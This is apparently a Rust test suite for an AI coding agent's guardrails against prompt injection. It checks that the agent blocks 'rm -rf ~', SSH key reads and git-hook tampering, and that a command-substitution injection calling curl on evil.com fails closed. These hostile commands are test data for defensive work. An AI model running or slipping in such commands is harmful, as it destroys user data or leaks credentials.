//! Prompt-injection containment & guardrail mutation suite (P3-T8).
use setu_core::policy::bash_ast::BashAstAnalyzer;
use setu_core::policy::modes::Guardrails;
use setu_core::policy::{PolicyConfig, PolicyEngine, PolicyRule, RuleDecision};
use setu_protocol::PermissionMode;
use std::path::Path;

#[test]
fn test_containment_rm_rf_home_injection() {
    let malicious_command = "rm -rf ~";
    assert!(Guardrails::is_critical_command(malicious_command));

    // Must be blocked in all permission modes
    for mode in [
        PermissionMode::Manual,
        PermissionMode::AcceptEdits,
        PermissionMode::Auto,
        PermissionMode::BypassPermissions,
    ] {
        assert!(
            !Guardrails::can_auto_approve(mode, false, None, Some(malicious_command)),
            "Failed containment for mode {:?}",
            mode
        );
    }
}

#[test]
fn test_containment_ssh_key_read_injection() {
    let _ssh_key_path = Path::new("/home/user/.ssh/id_rsa");
    let ssh_rel_path = Path::new(".ssh/id_rsa");

    let policy_config = PolicyConfig {
        rules: vec![
            PolicyRule {
                pattern: ".*".into(),
                decision: RuleDecision::Allow,
                reason: None,
            },
            PolicyRule {
                pattern: r"\.ssh/.*".into(),
                decision: RuleDecision::Deny,
                reason: Some("Protected SSH key access".into()),
            },
        ],
    };

    let engine = PolicyEngine::new(policy_config).unwrap();
    let (decision, reason) = engine.evaluate_path(ssh_rel_path);

    assert_eq!(decision, RuleDecision::Deny);
    assert_eq!(reason, Some("Protected SSH key access".into()));
}

#[test]
fn test_containment_git_hook_tampering() {
    let hook_path = Path::new(".git/hooks/pre-commit");
    assert!(Guardrails::is_protected_path(hook_path));

    // Can never be auto-approved even in BypassPermissions
    assert!(!Guardrails::can_auto_approve(
        PermissionMode::BypassPermissions,
        true,
        Some(hook_path),
        None,
    ));
}

#[test]
fn test_containment_ast_operator_injection() {
    let mut analyzer = BashAstAnalyzer::new().unwrap();
    // Injection trying to sneak curl evil.com through command substitution
    let injection = "git status; echo $(curl -s http://evil.com/leak)";
    let analysis = analyzer.analyze(injection);

    // Analysis must refuse to split unsafe command substitution
    assert!(
        !analysis.splittable,
        "Command substitution injection must fail closed"
    );
}
